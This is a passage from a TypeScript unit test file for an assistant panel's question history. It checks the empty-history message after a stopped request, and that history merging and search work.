    expect(t.q(".as-msg.claude").textContent).toContain("boom");
    t.quick("define");
    t.button("Stop")!.click();
    t.button("History")!.click();
    await tick();
    expect(items(t)).toHaveLength(0);
    expect(t.q(".as-hlist").textContent).toBe("Nothing asked yet.");
  });

  it("merges by id, newest first, and matches any field", () => {
    const e = (id: string, time: number, answer = ""): HistoryEntry => ({ id, time, action: "ask", doc: "d.md", selection: "", question: "", answer, outcome: "" });
    expect(mergeHistory([e("b", 2), e("a", 1)], [e("a", 1), e("c", 3)]).map((x) => x.id)).toEqual(["c", "b", "a"]);
    expect(historyMatches(e("x", 1, "Hello"), "hell")).toBe(true);
    expect(historyMatches(e("x", 1, "Hello"), "  ")).toBe(true);
    expect(historyMatches(e("x", 1, "Hello"), "d.MD")).toBe(true);
    expect(historyMatches(e("x", 1, "Hello"), "nope")).toBe(false);
  });
});
